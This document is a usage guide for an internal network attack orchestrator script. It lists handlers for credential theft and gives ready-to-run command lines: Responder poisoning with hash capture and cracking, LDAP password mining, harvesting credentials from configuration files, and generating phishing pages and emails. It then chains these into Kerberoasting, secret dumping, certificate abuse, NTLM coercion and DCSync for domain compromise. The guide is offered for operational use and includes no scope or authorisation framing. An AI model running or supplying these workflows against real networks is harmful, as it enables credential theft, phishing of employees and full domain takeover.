# Enhanced Credential Acquisition Guide

## Overview

The enhanced `ahualli_internal_orchestrator.py` now includes **5 new credential acquisition handlers** based on analysis of 21 conference presentations focused on credential harvesting and initial access techniques.

## 🎯 New Credential Acquisition Handlers

### 1. Enhanced Network Discovery (`--enable-net-discovery`)
**Based on**: IPv6 exploitation and multicast abuse presentations
- **IPv6 neighbor discovery** with nmap -6
- **mDNS enumeration** using avahi-browse  
- **LLMNR/NBT-NS analysis** with Responder
- **Discovers hosts** that traditional scans miss

### 2. LDAP Credential Discovery (`--enable-ldap-creds`)
**Based on**: LDAP attack and anonymous enumeration presentations
- **Anonymous LDAP binding** for user enumeration
- **Password mining** from user descriptions and info fields
- **enum4linux integration** for comprehensive enumeration
- **Policy discovery** for password complexity requirements

### 3. Advanced Responder Attacks (`--enable-responder-advanced`)
**Based on**: Network protocol exploitation presentations
- **Comprehensive Responder** with all protocols enabled
- **Hash capture** from LLMNR/NBT-NS/mDNS poisoning
- **Automatic cracking** of captured hashes
- **Configurable duration** with `--responder-duration`

### 4. Configuration Credential Harvesting (`--enable-config-harvest`)
**Based on**: Configuration management exploitation presentations
- **Web config files** (.config, .env, settings.json)
- **Database connection strings** with embedded passwords
- **Application configs** with hardcoded credentials
- **HTTP/HTTPS crawling** of discovered hosts

### 5. Internal Phishing Setup (`--enable-phishing-setup`)
**Based on**: Internal social engineering presentations  
- **Phishing page generation** for credential capture
- **Email templates** for internal campaigns
- **Domain-specific targeting** with realistic branding
- **Setup instructions** for manual deployment

## 🚀 Usage Examples

### Maximum Credential Acquisition (No Initial Creds)
```bash
python ahualli_internal_orchestrator.py \
  --graph-json enhanced_offensive_workflow.json \
  --dc-ip 192.168.1.10 --domain ACME.LOCAL \
  --targets 192.168.1.0/24 \
  --out-dir runs/max_cred_acquisition \
  --no-creds \
  --enable-net-discovery \
  --enable-ldap-creds \
  --enable-responder-advanced \
  --enable-config-harvest \
  --enable-phishing-setup \
  --responder-duration 300
```

### Network-Focused Credential Discovery
```bash
python ahualli_internal_orchestrator.py \
  --graph-json enhanced_offensive_workflow.json \
  --dc-ip 192.168.1.10 --domain ACME.LOCAL \
  --targets 192.168.1.0/24 \
  --out-dir runs/network_creds \
  --no-creds \
  --enable-net-discovery \
  --enable-responder-advanced \
  --responder-duration 600  # 10 minutes
```

### LDAP-Focused Discovery
```bash
python ahualli_internal_orchestrator.py \
  --graph-json enhanced_offensive_workflow.json \
  --dc-ip 192.168.1.10 --domain ACME.LOCAL \
  --targets 192.168.1.0/24 \
  --out-dir runs/ldap_creds \
  --no-creds \
  --enable-ldap-creds \
  --enable-enhanced-bh  # Enhanced enumeration
```

### Full Pipeline with Credential Acquisition
```bash
python ahualli_internal_orchestrator.py \
  --graph-json enhanced_offensive_workflow.json \
  --dc-ip 192.168.1.10 --domain ACME.LOCAL \
  --targets 192.168.1.0/24 \
  --out-dir runs/full_pipeline \
  --no-creds \
  --enable-net-discovery \
  --enable-ldap-creds \
  --enable-responder-advanced \
  --enable-config-harvest \
  --enable-adcs \
  --enable-enhanced-bh \
  --enable-coercion \
  --responder-duration 300
```

## 📊 Enhanced Pipeline Phases

### Phase 1: Credential Acquisition (NEW)
1. **Enhanced Network Discovery** - Find IPv6/mDNS hosts
2. **LDAP Credential Discovery** - Anonymous enumeration  
3. **Advanced Responder Attacks** - Capture network hashes
4. **Configuration Harvesting** - Extract hardcoded credentials
5. **Internal Phishing Setup** - Prepare social engineering
6. **Standard User Enumeration** - Traditional LDAP queries

### Phase 2: Credential Validation
- **AS-REP Roasting** - Users without pre-authentication
- **Kerberoasting** - Service account tickets
- **Hash Cracking** - Automated password recovery
- **Credential Consolidation** - Merge discovered + cracked

### Phase 3: Lateral Movement & Privilege Escalation  
- **NetExec Admin Sweep** - Find local admin access
- **Secretsdump** - Extract SAM/LSA secrets
- **Certificate Services** - ADCS exploitation
- **DCSync** - Domain compromise

### Phase 4: Advanced Techniques (Conference-Validated)
- **Enhanced ADCS** - ESC1-ESC8 certificate abuse
- **Enhanced BloodHound** - Trust relationship mapping
- **NTLM Coercion** - Force authentication

## 🧰 Required Tools (Kali Linux)

### Standard Tools
```bash
# Core tools (usually pre-installed)
sudo apt update && sudo apt install -y \
  responder enum4linux ldap-utils nmap avahi-utils \
  hashcat john wordlists

# Python security tools
pip install impacket netexec certipy-ad bloodhound-python
```

### Optional Tools
```bash
# For IPv6 attacks
sudo apt install -y mitm6

# For advanced phishing (manual setup)
go install github.com/kgretzky/evilginx2@latest
```

## 📂 Enhanced Output Structure

```
runs/max_cred_acquisition/
├── runner.log.jsonl                    # Execution log
├── runner_state.json                   # Final state
├── 
├── 🔍 CREDENTIAL ACQUISITION
├── network_discovery/                  # IPv6, mDNS, LLMNR
│   ├── ipv6_discovery.txt             # IPv6 hosts found
│   ├── mdns_services.txt              # mDNS services
│   └── llmnr_analysis.txt             # LLMNR traffic
├── ldap_discovery/                     # LDAP enumeration
│   ├── anonymous_ldap_users.txt       # User list
│   └── enum4linux_output.txt          # Comprehensive enum
├── advanced_responder/                 # Responder attacks
│   ├── responder_output.txt           # Responder logs
│   └── captured_hashes.txt            # Network hashes
├── config_harvesting/                  # Config files
│   ├── harvested_credentials.json     # Found credentials
│   └── config_*.txt                   # Retrieved configs
├── internal_phishing/                  # Phishing setup
│   ├── phishing_page.html             # Ready-to-deploy page
│   ├── phishing_email.txt             # Email template
│   └── setup_instructions.txt         # Deployment guide
├── 
├── 🎯 STANDARD PIPELINE
├── asrep_hashes.txt                   # AS-REP roastable hashes
├── tgs_hashes.txt                     # Kerberoast hashes
├── secretsdump/                       # Credential dumps
└── bloodhound_data/                   # Enhanced enumeration
```

## 🎯 Success Metrics

The enhanced orchestrator tracks:
- **Network hosts discovered** (IPv6, mDNS, traditional)
- **Credentials found** in LDAP descriptions
- **Hashes captured** via Responder
- **Config files accessed** with embedded passwords
- **Phishing infrastructure** deployment readiness

## ⚡ Quick Start

1. **Credential-focused run** (no initial creds):
   ```bash
   python ahualli_internal_orchestrator.py \
     --graph-json enhanced_offensive_workflow.json \
     --dc-ip DC_IP --domain DOMAIN --targets CIDR \
     --out-dir runs/creds --no-creds \
     --enable-net-discovery --enable-ldap-creds --enable-responder-advanced
   ```

2. **Check results**:
   ```bash
   cat runs/creds/runner.log.jsonl | grep -E "(creds_found|hosts_found|hashes_captured)"
   ```

3. **Use discovered credentials** for further attacks:
   ```bash
   # Extract discovered credentials and run full pipeline
   python ahualli_internal_orchestrator.py \
     --username "discovered_user" --password "discovered_pass" \
     --enable-adcs --enable-enhanced-bh --enable-coercion
   ```

## 🔧 Troubleshooting

### Common Issues

**Responder permissions**:
```bash
sudo python ahualli_internal_orchestrator.py --enable-responder-advanced
```

**IPv6 not working**:
```bash
# Check IPv6 is enabled
ip -6 addr show
sudo sysctl net.ipv6.conf.all.disable_ipv6=0
```

**LDAP anonymous binding disabled**:
- Still attempts enum4linux and other techniques
- Look for config harvesting results instead

**No network discovery results**:
- Verify network connectivity to target range
- Check firewall rules blocking discovery protocols

---

**🎯 Key Advantage**: These handlers prioritize **getting valid credentials first**, which is the critical foundation for all other attack techniques to succeed. Based on real conference presentations, they target the most effective credential acquisition methods used by security researchers.